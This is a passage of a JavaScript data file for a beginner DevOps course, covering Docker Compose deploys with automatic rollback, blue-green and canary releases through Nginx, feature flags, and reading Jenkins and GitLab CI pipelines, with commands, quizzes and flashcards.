    interview: [['How do you handle secrets in a pipeline?', 'They are in the secret store of the CI system or in a vault. Only the step that needs a secret gets it. I prefer short-lived tokens, and I replace a key at once when it may be known.'], ['What is a supply chain attack in CI?', 'Somebody changes an action or a package that many pipelines use. Then this code runs with their rights. Pinning by commit number, small permissions and few actions make the damage smaller.'], ['What is script injection in GitHub Actions?', 'Text from outside, such as a title, is put into a script by `${{ }}` and runs as a command. The answer is to pass it as an environment variable, and to put it in quotes.']],
    docs: [gh('actions/how-tos/write-workflows/choose-what-workflows-do/use-secrets', 'Use secrets'), gh('actions/reference/security/secure-use', 'Use GitHub Actions safely'), gh('actions/concepts/security/script-injections', 'Script injections'), gh('actions/how-tos/deploy/configure-and-manage-deployments/manage-environments', 'Environments'), gh('actions/concepts/runners/self-hosted-runners', 'Self-hosted runners'), doc('CI/CD Security Cheat Sheet', 'https://cheatsheetseries.owasp.org/cheatsheets/CI_CD_Security_Cheat_Sheet.html', 'OWASP')],
    videos: [vid('dLoCVRLYAAk', 'GitHub Actions Secrets: Security Best Practices', 'Talking tech with Techielass', 'en'), vid('Mcjo5MeFNBM', 'STOP Leaking Secrets in GitHub Actions! Do This Instead', 'Techi Nik', 'en'), vid('GLTJrlABlOs', 'GitHub Actions Advanced — Matrix, Cache, Secrets | GitHub Full Course 2026 #09 Hindi', 'Tech Support Simplified Hindi', 'hi')],
    cards: [['A key got out. What is the first step?', 'Make it invalid, and create a new one.'], ['Tag or commit number for an action: which is safer?', 'The commit number.'], ['How do you use a pull request title safely in `run`?', 'Through `env`, then `"$TITLE"`.'], ['Does a pull request from a fork get your secrets?', 'No.']]
  },
  {
    id: '6-7', stage: 6, minutes: 60, title: 'Deploy and roll back',
    goal: 'Bring a new version live with one command, and let it go back by itself when it is sick.',
    why: ['This is the Friday of our story. The tests were green, but the shop did not start on the server. Three people looked for the old files for two hours.', 'Mistakes will always come through. A good team is not the one without mistakes. It is the one that is **back in one minute**.'],
    terms: [['Deploy', 'Bring a version to the place where people use it.'], ['Release', 'Let customers see it. It can be later than the deploy.'], ['Rollback', 'Go back to the last good version.'], ['Roll forward', 'Repair the mistake with a new version.'], ['Health check', 'A question that shows if a program is ready.'], ['Downtime', 'The time when the shop does not answer.'], ['Migration', 'A change of the tables in a database.']],
    explain: [
      ['A deploy in five steps', ['1. Remember which version runs now.', '2. Start the new one.', '3. Wait until its health check is green.', '4. Green: write down the new version.', '5. Red: start the old one again, and end with an error.']],
      ['Roll back first, think later', 'Customers are waiting. First bring the shop back, then look for the reason in peace. The old image is still there, because each version has its own tag.'],
      ['Why the tests did not see it', ['Our tests ask the function `answer`. They never start the server.', 'Version 1.2 listens on port 9000, but Docker asks on port 8000. Only the health check of the running container sees this.', 'The smoke test in the pipeline of lesson 5 would also stop it. Two nets are better than one.']],
      ['The database does not roll back', ['An old image is back in seconds. A deleted column is not.', 'So change tables in small steps: first **add** the new column, then use it, and delete the old one some days later.', 'Then the old and the new program both work with the same tables. Make a backup before.']],
      ['How does the pipeline reach the server?', ['A GitHub runner is somewhere in the internet. It cannot reach the practice server in your home.', '**Push:** the pipeline signs in to a cloud server with SSH. You do this in Stage 7.', '**Pull:** the server looks for new versions by itself. Kubernetes tools often work like this.', '**Own runner:** on the server, but only for private repositories.', 'Today you start the script by hand on the practice server. It costs nothing, and the script stays the same later.']],
      ['A short gap', 'Compose stops the old container before it starts the new one. For some seconds nobody answers. In the next lesson you close this gap.']
    ],
    analogy: 'A cook wants to change the tea recipe. The good cook keeps **the old pot on the stove** until people like the new tea. The other one pours the old tea away first, and then finds out that there is salt in the new one.',
    diagram: { title: 'What deploy.sh decides', type: 'flow', items: [['deploy.sh 1.2', 'Old version: 1.1'], ['Start 1.2', 'docker compose up --wait'], ['Healthy?', 'Docker asks /health'], ['Yes', 'Write 1.2 into .deployed'], ['No', 'Start 1.1 again, exit code 1']] },
    commandIntro: 'First remove the container of lesson 5, because it uses the same port: `docker rm -f api`. You need `app.py`, `requirements.txt`, and the `Dockerfile` with the `HEALTHCHECK` from Stage 5. Here we use local images. With the registry from lesson 5, set `IMAGE=ghcr.io/your-name/chaicart` and use commit numbers as tags.',
    commands: [
      c('Build version 1.0', 'docker build -q -t chaicart:1.0 .', [['-q', 'Prints only the ID of the image'], ['-t chaicart:1.0', 'Name and tag']], 'sha256:18f939e4848a2aac8975c88e701e5000eb8b6fff99b0f0e777fae7465d8d76d3', L('The ID is different.')),
      c('Build 1.1 with a new price', "sed -i 's/\"lemon\", 15/\"lemon\", 18/' app.py && docker build -q -t chaicart:1.1 .", [['sed -i', 'Lemon tea now costs 18']], 'sha256:28f939e4848a2aac8975c88e701e5000eb8b6fff99b0f0e777fae7465d8d76d3', L('The ID is different.')),
      c('Build 1.2 with a mistake inside', "sed -i 's/\"PORT\", \"8000\"/\"PORT\", \"9000\"/' app.py && docker build -q -t chaicart:1.2 .", [['"PORT", "9000"', 'The program now listens on the wrong door']], 'sha256:38f939e4848a2aac8975c88e701e5000eb8b6fff99b0f0e777fae7465d8d76d3', L('Remember to change the port back to 8000 after the lesson.')),
      c('Write the Compose file', make('compose.yaml', F.S6_COMPOSE), [['${IMAGE:-chaicart}', 'The name of the image. Without a value: `chaicart`'], ['${TAG:?...}', 'The version. Without a value Compose stops with this message'], ['VERSION: ${TAG}', 'The program can tell us its version']], QUIET),
      c('Write the deploy script', make('deploy.sh', F.S6_DEPLOY) + '\nchmod +x deploy.sh', [['set -euo pipefail', 'Stop at the first mistake'], ['old=$(cat .deployed ...)', 'The version that runs now. Empty at the first time'], ['--wait', 'Compose waits until the container is healthy'], ['--wait-timeout 90', 'But not longer than 90 seconds'], ['if start "$new"', 'Inside `if`, an error does not stop the script'], ['exit 1', 'The pipeline sees red, although the shop works again']], QUIET),
      c('The first deploy', './deploy.sh 1.0', [['1.0', 'The tag that you want']], 'Deploy 1.0 (now: nothing)\n[+] Running 2/2\n ✔ Network shop_default       Created\n ✔ Container shop-api-1       Healthy\nOK: 1.0 is live', L('Compose also shows times.')),
      c('A new version', './deploy.sh 1.1', [['1.1', 'The version with the new price']], 'Deploy 1.1 (now: 1.0)\n[+] Running 1/1\n ✔ Container shop-api-1       Healthy\nOK: 1.1 is live', L('Compose also shows times.')),
      c('The bad Friday release', './deploy.sh 1.2', [['1.2', 'The version with the wrong port']], 'Deploy 1.2 (now: 1.1)\n[+] Running 1/2\n ✘ Container shop-api-1       Error\ncontainer shop-api-1 is unhealthy\nFAILED: 1.2 is not healthy\n[+] Running 1/1\n ✔ Container shop-api-1       Healthy\nRolled back to 1.1', { sample: true, check: true, fails: true, note: 'On a real server this takes a minute or more, because Docker asks several times before it says "unhealthy".' }),
      c('What do customers see?', 'curl http://127.0.0.1:8080/health', [['/health', 'Also tells the version']], '{"status": "ok", "version": "1.1"}'),
      c('What is written down?', 'cat .deployed', [['.deployed', 'The last good version']], '1.1')
    ],
    errors: [
      ['"required variable TAG is missing a value"', 'You used `docker compose` without the script.', 'Write `TAG=$(cat .deployed) docker compose ps`.'],
      ['The new version is "healthy", but broken', 'The health check asks too little, or the image has none. Without one, `--wait` only waits until the container is running.', 'Let `/health` test what the program really needs.'],
      ['"No such image" at the rollback', 'Somebody deleted the old image.', 'Keep the last versions. Be careful with `docker image prune -a`.'],
      ['The rollback works, but the program shows database errors', 'The new version changed the tables.', 'Change tables in small steps that also fit the old version.'],
      ['Two people deploy at the same time', 'Nobody waits for the other.', 'Deploy only through the pipeline, with `concurrency: production`.']
    ],
    task: { intro: 'Play the bad Friday, but with a happy end.', steps: ['Build three versions like in the lesson.', 'Deploy 1.0, 1.1 and 1.2. Measure with `time` how long the rollback takes.', 'In a second terminal run `while true; do curl -s -m 1 127.0.0.1:8080/health || echo DOWN; sleep 1; done`. How long is the gap?', 'Deploy a tag that does not exist.', 'Make a file `RUNBOOK.md`: how to deploy, how to go back, whom to call.', 'Put the port back to 8000. Write a test that would have found the mistake.'], files: [['compose.yaml', F.S6_COMPOSE], ['deploy.sh', F.S6_DEPLOY]], check: ['A bad version goes back without my help', 'I know my rollback time in seconds', 'Another person can deploy with my runbook'] },
    fix: { scene: 'The script always says "OK", also when the new version is sick. The image has a health check.', code: 'start() {\n  TAG=$1 docker compose up -d\n}\n\nif start "$new"; then echo "OK: $new is live"; fi', ask: 'Which option of `docker compose up` is missing?', accept: [/^(TAG=\$1\s+)?(docker compose up\s+)?(-d\s+)?--wait(\s+--wait-timeout[= ]\d+)?(\s+-d)?$/], hint: 'Compose starts the container and goes on at once. It should do something else first.', answer: '--wait', why: 'Without `--wait`, the command ends with 0 as soon as the container is started. With it, Compose waits for "healthy", and ends with an error if that does not come.' },
    quiz: [
      q('A new version is broken and customers wait. What do you do first?', ['Go back to the last good version', 'Look for the reason in the code', 'Write a report', 'Restart the server three times'], 'First help the customers. The search can wait.'),
      q('Why does the script end with 1 after a good rollback?', ['Because the deploy failed, and the pipeline must show it', 'Because the shop is down', 'It is a mistake', 'Because Bash always does this'], 'The shop works, but the new version is not live. People must know it.'),
      q('What is hard to roll back?', ['A change of the database', 'A container', 'An image', 'A web page'], 'Data that you deleted or changed does not come back with the old image.'),
      q('What is the difference between deploy and release?', ['Deploy brings it to the server, release shows it to customers', 'There is none', 'Release is always first', 'Deploy is only for databases'], 'With feature flags you can do both on different days.')
    ],
    interview: [['How do you roll back?', 'Each version has its own image tag that nobody changes. The deploy script remembers the last good one, and starts it again when the health check fails. I also practise it, before I need it.'], ['Roll back or roll forward?', 'I roll back when it is fast and safe. I roll forward when going back would damage data, or when the repair is very small and tested.'], ['How do you change a database without downtime?', 'In steps. I add the new column, let the program write both, move the old data, switch the reading, and remove the old column later. Each step works with the version before it.']],
    docs: [doc('docker compose up', 'https://docs.docker.com/reference/cli/docker/compose/up/', 'Docker'), doc('Release Engineering', 'https://sre.google/sre-book/release-engineering/', 'Google SRE book'), gh('actions/how-tos/deploy/configure-and-manage-deployments/manage-environments', 'Environments for deployments'), doc('DORA metrics', 'https://dora.dev/guides/dora-metrics/', 'DORA')],
    videos: [vid('sQJq-MGEyB8', 'Rollback Procedures: Fix Deployments Fast', 'CodeLucky', 'en'), vid('c4Y3GI_MUnw', 'DevOps Rollback Strategies', 'Sakshi Gautam', 'en'), course],
    cards: [['What is a rollback?', 'Going back to the last good version.'], ['What does `docker compose up --wait` do?', 'It waits until the containers are running or healthy, or ends with an error.'], ['What does not come back with an old image?', 'Changes in the database.'], ['Deploy or release: which one do customers see?', 'The release.']]
  },
  {
    id: '6-8', stage: 6, minutes: 60, title: 'Blue-green, canary and feature flags',
    goal: 'Release without a gap, show a new version to a few customers first, and switch a feature on without a deploy.',
    why: ['The script from the last lesson stops the shop for some seconds. And if a mistake comes through, **all** customers have it.', 'There are safer ways: two versions side by side, a small group first, or a switch inside the program.'],
    terms: [['Blue-green', 'Two complete copies of the shop. One is live, and the other one is ready.'], ['Canary', 'A small part of the customers gets the new version first.'], ['Rolling update', 'Many copies are replaced one after the other.'], ['Feature flag', 'A switch in the program that turns a function on or off.'], ['Upstream', 'In Nginx: the group of programs behind it.'], ['Weight', 'How much of the traffic a server gets.'], ['Traffic', 'All requests that come in.']],
    explain: [
      ['Blue-green', ['Blue is live. You start green beside it and test it in peace.', 'Then Nginx sends everybody to green. This takes less than a second.', 'Something is wrong? Switch back to blue. It is still running.', 'The price: for some time you need the space for two copies.']],
      ['Canary', ['Nine of ten requests go to the old version, one goes to the new one.', 'Watch errors and speed. All good? Then 25, 50 and 100 percent.', 'The name comes from the birds that miners took with them. They showed bad air early.', 'With small numbers of customers it says little. One request in ten needs a lot of requests before you can trust it.']],
      ['Rolling update', 'With ten copies you replace one after the other. For a short time old and new run together. Kubernetes does this by itself, and you see it in Stage 9.'],
      ['Feature flags', ['The new code is already live, but **switched off**.', 'You turn it on for the team, then for 10 percent, then for everybody. No new deploy is needed.', 'The same customer must always see the same thing. So we calculate a number from the name, and do not use chance.', 'Old flags make the code hard to read. Delete them when the feature is on for all.']],
      ['Which one?', ['Small shop, short gap is fine: the script from lesson 7.', 'No gap, fast way back: blue-green.', 'Many customers, big risk: canary.', 'The business decides the moment: feature flag.', 'For all of them: both versions must work with the **same database**.']]
    ],
    analogy: 'Blue-green is a **second kitchen** beside the first one: you only move the sign. Canary is **one free cup** of the new tea for every tenth guest. A feature flag is the **light switch** for a new lamp: the lamp already hangs there, and you choose the moment.',
    diagram: { title: 'Nginx decides who sees what', type: 'layers', items: [['Customers', 'Always the same address'], ['Nginx on 8080', 'Sends them on'], ['Blue on 8001', 'Version 1.0'], ['Green on 8002', 'Version 2.0'], ['Database', 'The same for both']] },
    commandIntro: 'You need two images, `chaicart:1.0` and `chaicart:2.0`, built as in lesson 7. You also need Nginx: `sudo apt install -y nginx`. If something from lesson 7 still uses port 8080, stop it first with `docker rm -f shop-api-1`.',
    commands: [
      c('Write the two copies', make('compose.yaml', F.S6_COLORS), [['blue / green', 'Two services with the same program'], ['${BLUE:-1.0}', 'The version of blue. Without a value 1.0'], ['127.0.0.1:8001', 'Only Nginx on this server reaches them']], QUIET),
      c('Start both', 'docker compose up -d', [['up -d', 'Both copies run side by side']], '[+] Running 3/3\n ✔ Network shop_default       Created\n ✔ Container shop-blue-1      Started\n ✔ Container shop-green-1     Started', L('Compose also shows times.')),
      c('Give Nginx the public door', make('shop.conf', F.S6_SITE) + '\nsudo cp shop.conf /etc/nginx/conf.d/shop.conf', [['listen 8080', 'The door for customers'], ['proxy_pass http://chaicart', '`chaicart` is not a website. It is the group that the next script writes']], QUIET),
      c('Write the switch', make('switch.sh', F.S6_SWITCH) + '\nchmod +x switch.sh', [['case', 'Chooses the port for the colour'], ['curl ... /health', 'A sick version does not go live'], ['upstream chaicart { ... }', 'The group with one server'], ['nginx -t', 'Tests the settings. With a mistake the script stops here'], ['systemctl reload nginx', 'New settings without a gap']], QUIET),
      c('Blue goes live', 'sudo ./switch.sh blue', [['sudo', 'The script writes in `/etc`']], '{"status": "ok", "version": "1.0"}\nnginx: the configuration file /etc/nginx/nginx.conf syntax is ok\nnginx: configuration file /etc/nginx/nginx.conf test is successful\nCustomers now see blue'),
      c('Switch to green', 'sudo ./switch.sh green', [['green', 'Version 2.0']], '{"status": "ok", "version": "2.0"}\nnginx: the configuration file /etc/nginx/nginx.conf syntax is ok\nnginx: configuration file /etc/nginx/nginx.conf test is successful\nCustomers now see green'),
      c('Ask at the public door', 'curl http://127.0.0.1:8080/health', [['8080', 'The address stays the same for customers']], '{"status": "ok", "version": "2.0"}'),
      c('Now a canary: one of ten', "echo 'upstream chaicart { server 127.0.0.1:8001 weight=9; server 127.0.0.1:8002 weight=1; }' | sudo tee /etc/nginx/conf.d/live.conf", [['weight=9', 'Nine parts for blue'], ['weight=1', 'One part for green'], ['sudo tee', 'Writes the file with the rights of root']], 'upstream chaicart { server 127.0.0.1:8001 weight=9; server 127.0.0.1:8002 weight=1; }'),
      c('Test and load the settings', 'sudo nginx -t && sudo systemctl reload nginx', [['&&', 'Load only when the test is good']], 'nginx: the configuration file /etc/nginx/nginx.conf syntax is ok\nnginx: configuration file /etc/nginx/nginx.conf test is successful'),
      c('Count twenty requests', 'for i in {1..20}; do curl -s http://127.0.0.1:8080/health; done | sort | uniq -c', [['{1..20}', 'Twenty times'], ['sort | uniq -c', 'Counts equal lines']], '     18 {"status": "ok", "version": "1.0"}\n      2 {"status": "ok", "version": "2.0"}', { sample: true, check: true, note: 'A real Nginx has several workers, and each one counts for itself. So you get about these numbers, not exactly.' }),
      c('Write a feature flag', make('flags.py', F.S6_FLAGS), [['FLAG_NEW_MENU', 'The switch, a number from 0 to 100'], ['zlib.crc32(...)', 'Calculates a number from the name. The same name always gives the same number'], ['% 100 < percent', 'A number from 0 to 99. Is it below our limit?']], QUIET),
      c('Turn it on for a quarter', 'FLAG_NEW_MENU=25 python3 flags.py Asha Ravi Meena Priya', [['FLAG_NEW_MENU=25', 'About 25 percent of all customers']], 'Asha sees the old menu\nRavi sees the old menu\nMeena sees the new menu\nPriya sees the new menu', { note: 'Two of four is not 25 percent! With only four names this is normal. Try it with thousands. Meena keeps the new menu when you go up to 50.' })
    ],
    errors: [
      ['"host not found in upstream \\"chaicart\\""', 'The file with the `upstream` is missing.', 'Run `sudo ./switch.sh blue` first.'],
      ['"duplicate upstream \\"chaicart\\""', 'Two files describe the same group.', '`grep -r upstream /etc/nginx/conf.d`, and delete one.'],
      ['"502 Bad Gateway"', 'The version behind Nginx is not running.', '`docker compose ps`, then switch back to the other colour.'],
      ['A customer is signed out after the switch', 'The sign-in was in the memory of the old copy.', 'Keep it outside, for example in Redis or in the database.'],
      ['The canary has errors, but nobody saw them', 'Nobody compared the two versions.', 'Watch the error rate for each version. You learn this in Stage 10.']
    ],
    task: { intro: 'Try all three ways.', steps: ['Start blue and green, and switch four times. Watch with a `curl` loop: is there a gap?', 'Stop green, and try to switch to it. What does the script say?', 'Make a canary with 9 to 1, then 1 to 1. Count 100 requests each time.', 'Put `is_on` into `app.py`: with the flag on, the menu shows one more tea.', 'Go from 0 to 50 to 100 percent without a new image. Restart the container with the new value.', 'Write five lines: which way would you choose for ChaiCart, and why?'], files: [['compose.yaml', F.S6_COLORS], ['shop.conf', F.S6_SITE], ['switch.sh', F.S6_SWITCH], ['flags.py', F.S6_FLAGS]], check: ['I switched without a failed request', 'I can explain blue-green and canary to a friend', 'I know why old flags must be deleted'] },
    fix: { scene: 'Only one of ten customers should get the new version on port 8002. But half of them see it.', code: 'upstream chaicart {\n    server 127.0.0.1:8001;\n    server 127.0.0.1:8002;\n}', ask: 'Write the complete line for port 8001, so that it gets nine parts and 8002 keeps one part.', accept: [/^server\s+127\.0\.0\.1:8001\s+weight=9\s*;$/], hint: 'Without a word, every server has the weight 1.', answer: 'server 127.0.0.1:8001 weight=9;', why: 'Nginx shares the requests by weight. With 9 and 1, nine of ten go to the old version.' },
    quiz: [
      q('What is the big advantage of blue-green?', ['The way back is only one switch', 'It needs less memory', 'It needs no tests', 'It repairs the database'], 'The old version still runs beside the new one.'),
      q('What is a canary release?', ['A few customers get the new version first', 'All customers get it at night', 'The version has a yellow colour', 'Only the tests see it'], 'A mistake then hurts only a small group.'),
      q('Why do we calculate the group from the name of the customer?', ['So that a customer always sees the same version', 'Because it is more random', 'To sort the names', 'To hide the names'], 'With real chance, the menu would change at each visit.'),
      q('What do blue-green, canary and flags all need?', ['Both versions must work with the same database', 'Ten servers', 'Kubernetes', 'A paid tool'], 'Old and new run at the same time, and use the same data.')
    ],
    interview: [['Compare blue-green and canary.', 'Blue-green switches all traffic at once between two complete copies, and the way back is very fast. Canary sends a small part first and grows, so fewer customers see a mistake. But it needs good monitoring.'], ['What is a feature flag, and what is the danger?', 'It turns a function on or off without a deploy, so deploy and release are separate. Too many old flags make the code hard to test, so each flag needs an owner and an end date.'], ['How do you know that a canary is good?', 'I compare errors, response time and a business number, such as orders, with the old version. I set the limits before the start, and roll back when they are passed.']],
    docs: [doc('Blue Green Deployment', 'https://martinfowler.com/bliki/BlueGreenDeployment.html', 'Martin Fowler'), doc('Canary Release', 'https://martinfowler.com/bliki/CanaryRelease.html', 'Martin Fowler'), doc('Feature Toggles', 'https://martinfowler.com/articles/feature-toggles.html', 'Martin Fowler'), doc('Nginx upstream', 'https://nginx.org/en/docs/http/ngx_http_upstream_module.html', 'nginx.org'), doc('Controlling Nginx: reload', 'https://nginx.org/en/docs/control.html', 'nginx.org'), doc('OpenFeature: a standard for flags', 'https://openfeature.dev/', 'OpenFeature')],
    videos: [vid('AWVTKBUnoIg', 'Top 5 Most-Used Deployment Strategies', 'ByteByteGo', 'en'), vid('H5z70EBtEow', 'Deployment Strategies Explained: Blue-Green vs. Canary vs. Rolling', 'CodeLucky', 'en'), course],
    cards: [['Blue-green in one sentence?', 'Two complete copies, and a switch between them.'], ['Canary in one sentence?', 'A small part of the customers gets the new version first.'], ['What does `weight=9` do in Nginx?', 'This server gets nine parts of the requests.'], ['Why delete old feature flags?', 'They make the code hard to read and to test.']]
  },
  {
    id: '6-9', stage: 6, minutes: 50, title: 'Jenkins and GitLab CI',
    goal: 'Read a Jenkinsfile and a GitLab pipeline, and move your ideas from one tool to another.',
    why: ['Many job offers name Jenkins or GitLab. You will meet pipelines that are older than GitHub Actions.', 'The good news: you already know the ideas. Only the words are different. And because our work is in the Makefile, the pipeline files stay short.'],
    terms: [['Jenkins', 'A free CI server that you run yourself.'], ['Jenkinsfile', 'The pipeline of Jenkins, saved in the repository.'], ['Agent', 'In Jenkins: the machine that does the work.'], ['Stage', 'A named part of a pipeline, such as "Test".'], ['Plugin', 'An addition to Jenkins, made by many different people.'], ['GitLab', 'A platform like GitHub, with its own CI.'], ['.gitlab-ci.yml', 'The pipeline file of GitLab, in the main folder of the repository.']],
    explain: [
      ['The same thing, three names', ['The file: `.github/workflows/ci.yml`, `Jenkinsfile`, `.gitlab-ci.yml`.', 'The machine: runner, **agent**, runner.', 'A command: `run: make test`, `sh \'make test\'`, `script: - make test`.', 'Order: GitHub uses `needs`. In Jenkins the stages run from top to bottom. In GitLab the list `stages` gives the order, and jobs of the same stage run side by side.', 'Keep a file: `upload-artifact`, `archiveArtifacts`, `artifacts: paths`.', 'Commit number: `GITHUB_SHA`, `GIT_COMMIT`, `CI_COMMIT_SHA`.']],
      ['Jenkins', ['**Good:** free, very flexible, and it runs in your own network.', '**Hard:** you do the work yourself. Updates, backups and plugins are your job.', 'An old Jenkins on the open internet is a favourite target. Keep it behind a VPN, and update it.', 'The project recommends more than 4 GB of memory for a small team. For a first look less is enough.']],
      ['GitLab CI', ['Code, pipeline and registry are in one product. You can use gitlab.com or your own server.', 'Each job normally runs in a container. `image:` says which one.', '**Money:** gitlab.com has a monthly limit for free pipeline minutes. Read the price page before you start, and do not enter a card for practice. With your own runner you use your own machine.']],
      ['How to move a pipeline', ['Put the real work into scripts and a Makefile. Then only the frame changes.', 'Move one job, compare the results, then move the next one.', 'Do not forget the secrets. They are not in the file.']],
      ['Is our pipeline good?', ['The DORA research team uses five numbers: how long a change needs to go live, how often you deploy, how many deploys fail, how fast you recover, and how much unplanned repair work follows.', 'Use them to see if **you** get better. Do not use them to compare people.']]
    ],
    analogy: 'A driver knows roads, signs and rules. In a rented car the light switch is in another place, and after ten minutes it does not matter. Pipelines are the same: learn **driving**, not only one car.',
    diagram: { title: 'One idea, three tools', type: 'board', items: [['GitHub Actions', ['Workflow', 'Job', 'Step', 'Runner']], ['Jenkins', ['Pipeline', 'Stage', 'Step', 'Agent']], ['GitLab CI', ['Pipeline', 'Stage and job', 'Script line', 'Runner']]] },
    commandIntro: 'Jenkins runs in Docker on your practice server. The image has several hundred megabytes. You need no account, and it costs nothing.',
    commands: [
      c('Start Jenkins', 'docker run -d --name jenkins -p 127.0.0.1:8080:8080 -v jenkins-home:/var/jenkins_home jenkins/jenkins:lts-jdk21', [['127.0.0.1:8080', 'Only this machine can open it. This is important'], ['-v jenkins-home:...', 'Jobs and settings stay when the container is deleted'], ['lts-jdk21', 'The version with long support, with Java 21']], "Unable to find image 'jenkins/jenkins:lts-jdk21' locally\nlts-jdk21: Pulling from jenkins/jenkins\n...\nStatus: Downloaded newer image for jenkins/jenkins:lts-jdk21\nc0643d2d4fce37105c4f8b9ad72cd29cc42b8427a9f50becc5cf2331c8c2836e", { sample: true, note: 'Shortened. The first start needs a minute or two.' }),
      c('Read the first password', 'docker exec jenkins cat /var/jenkins_home/secrets/initialAdminPassword', [['docker exec', 'Runs a command inside the container'], ['initialAdminPassword', 'Jenkins makes it at the first start']], 'dbf44fcf9349c2e51e30ddc785d304ea', { sample: true, note: 'Yours is different. "No such file" means: wait a little longer.' }),
      c('Does it answer?', 'curl -sI http://127.0.0.1:8080 | head -n 1', [['-I', 'Only the head of the answer'], ['head -n 1', 'Only the first line']], 'HTTP/1.1 403 Forbidden', { note: '403 is right: you are not signed in. On your laptop make a tunnel with `ssh -L 8080:127.0.0.1:8080 SERVER`, and open `http://localhost:8080` in the browser.' }),
      c('Write the pipeline for Jenkins', make('Jenkinsfile', F.S6_JENKINS), [['agent any', 'Any free machine'], ['stage(\'Test\')', 'A named part, shown as a column on the page'], ["sh 'make test'", 'A shell command'], ["when { branch 'main' }", 'Only for main. This needs a "Multibranch Pipeline" job'], ['post { failure', 'Runs at the end when something is red']], QUIET, { note: 'The official Jenkins image has no `make` and no Python. For real builds you connect an agent that has them.' }),
      c('Write the pipeline for GitLab', make('.gitlab-ci.yml', F.S6_GITLAB), [['stages', 'The order: first test, then package'], ['image: python:3.12', 'Each job runs in this container'], ['script', 'The commands'], ['artifacts', 'Files that GitLab keeps'], ['rules: if', 'When this job runs']], QUIET),
      c('All of them do the same', 'make package VERSION=build-1', [['make package', 'The command that GitHub, Jenkins, GitLab and you use']], 'python3 -m unittest\n....\n----------------------------------------------------------------------\nRan 4 tests in 0.001s\n\nOK\nmkdir -p dist\ntar -czf dist/chaicart-build-1.tar.gz app.py requirements.txt\ncd dist && sha256sum chaicart-build-1.tar.gz > chaicart-build-1.tar.gz.sha256', L('The time is different on your machine.')),
      c('Clean up', 'docker rm -f jenkins && docker volume rm jenkins-home', [['rm -f', 'Stops and deletes the container'], ['volume rm', 'Deletes all Jenkins data. Do this only with a practice server']], 'jenkins\njenkins-home')
    ],
    errors: [
      ['"make: not found" in Jenkins', 'The agent does not have the tool.', 'Use an agent or an image that has it.'],
      ['"docker: not found" in Jenkins', 'Jenkins runs in a container without Docker.', 'Connect an agent with Docker. Do not simply give Jenkins the Docker socket: this is the same as root on the server.'],
      ['The stage "Package" is always skipped', '`when { branch }` works only in a Multibranch Pipeline.', 'Make this type of job.'],
      ['"This GitLab CI configuration is invalid"', 'A mistake in the YAML or a stage that is not in the list.', 'Use the Pipeline Editor in GitLab. It checks the file.'],
      ['Port 8080 is already in use', 'Something from the last lessons is running.', 'Find it with `sudo ss -ltnp`, or use `-p 127.0.0.1:8090:8080`.']
    ],
    task: { intro: 'See a second CI tool from the inside.', steps: ['Start Jenkins, and open it through the SSH tunnel.', 'Install the suggested plugins, and make a user with a strong password.', 'Make a job of the type Pipeline with one stage that says `echo "Hello ChaiCart"`.', 'Write both pipeline files into your repository.', 'Make a table with ten words: GitHub Actions, Jenkins, GitLab CI.', 'Stop Jenkins, and look with `free -h` how much memory comes back.'], files: [['Jenkinsfile', F.S6_JENKINS], ['.gitlab-ci.yml', F.S6_GITLAB]], check: ['I ran one pipeline in Jenkins', 'I can read all three files', 'My Jenkins was never open to the internet'] },
    fix: { scene: 'GitLab refuses this file: "package job: chosen stage does not exist".', code: 'stages:\n  - test\n\npackage:\n  stage: package\n  script:\n    - make package', ask: 'Which line must be added to the list `stages`?', accept: [/^-\s*["']?package["']?$/], hint: 'The job wants a stage that the list does not know.', answer: '- package', why: 'The list `stages` names all stages in their order. A job can only use a name from this list.' },
    quiz: [
      q('What is the Jenkins word for a runner?', ['Agent', 'Stage', 'Plugin', 'Pipeline'], 'The agent is the machine that does the work.'),
      q('What is the biggest cost of Jenkins?', ['The time to run it, update it and protect it', 'The price of the program', 'A licence for each user', 'The Jenkinsfile'], 'The program is free, but you take care of the server.'),
      q('Why do we call `make test` in every pipeline?', ['The work stays the same when the tool changes', 'Jenkins knows only make', 'It is faster than Python', 'GitLab does not allow other commands'], 'Then only a short frame must be written again.'),
      q('Two GitLab jobs have the same stage. What happens?', ['They can run side by side', 'The second one is deleted', 'GitLab shows an error', 'They run in one container'], 'Jobs in one stage are parallel, and the next stage waits for them.')
    ],
    interview: [['Compare Jenkins and GitHub Actions.', 'Jenkins runs on your own server, is very flexible and has many plugins, but you maintain it. GitHub Actions needs no server, and lives beside the code. But it is tied to GitHub, and private use has limits.'], ['How would you move a pipeline from Jenkins to GitHub Actions?', 'First I put the commands into scripts. Then I move one stage at a time, set the secrets again, let both pipelines run beside each other, and compare the results.'], ['Which numbers show a healthy delivery?', 'The DORA metrics: change lead time, deployment frequency, change fail rate, failed deployment recovery time and deployment rework rate. I look at the trend of one team, not at a competition.']],
    docs: [doc('Jenkins in Docker', 'https://www.jenkins.io/doc/book/installing/docker/', 'Jenkins'), doc('Using a Jenkinsfile', 'https://www.jenkins.io/doc/book/pipeline/jenkinsfile/', 'Jenkins'), doc('Pipeline syntax', 'https://www.jenkins.io/doc/book/pipeline/syntax/', 'Jenkins'), doc('GitLab CI/CD: quick start', 'https://docs.gitlab.com/ci/quick_start/', 'GitLab'), doc('GitLab CI/CD YAML', 'https://docs.gitlab.com/ci/yaml/', 'GitLab'), gh('actions/tutorials/migrate-to-github-actions/manual-migrations/migrate-from-jenkins', 'From Jenkins to GitHub Actions'), doc('DORA metrics', 'https://dora.dev/guides/dora-metrics/', 'DORA')],
    videos: [vid('kVoqOmbZ124', "What is a Jenkinsfile? A Beginner's Guide to CI/CD Pipelines", 'KodeKloud', 'en'), vid('MY1w7sWW5ms', 'Jenkinsfile - Jenkins Pipeline Tutorial for Beginners 3/4', 'TechWorld with Nana', 'en'), vid('wwNWgG5htxs', 'EASIEST Jenkins CICD Pipeline Tutorial for DevOps Engineers // DevOps Bootcamp Day 4 (Hindi)', 'TrainWithShubham', 'hi'), vid('TzvOeK_Y4aQ', '#8 | Jenkins Automation in Hindi | Introduction to Jenkins Pipelines | Basic Pipeline Creation', 'LogicOps Lab - Hindi', 'hi')],
    cards: [['What is a runner called in Jenkins?', 'An agent.'], ['Which file does GitLab read?', '`.gitlab-ci.yml`'], ['How do you run a command in a Jenkinsfile?', "`sh 'make test'`"], ['How do you make a pipeline easy to move?', 'Put the work into scripts and a Makefile.']]
  }
  );
})();
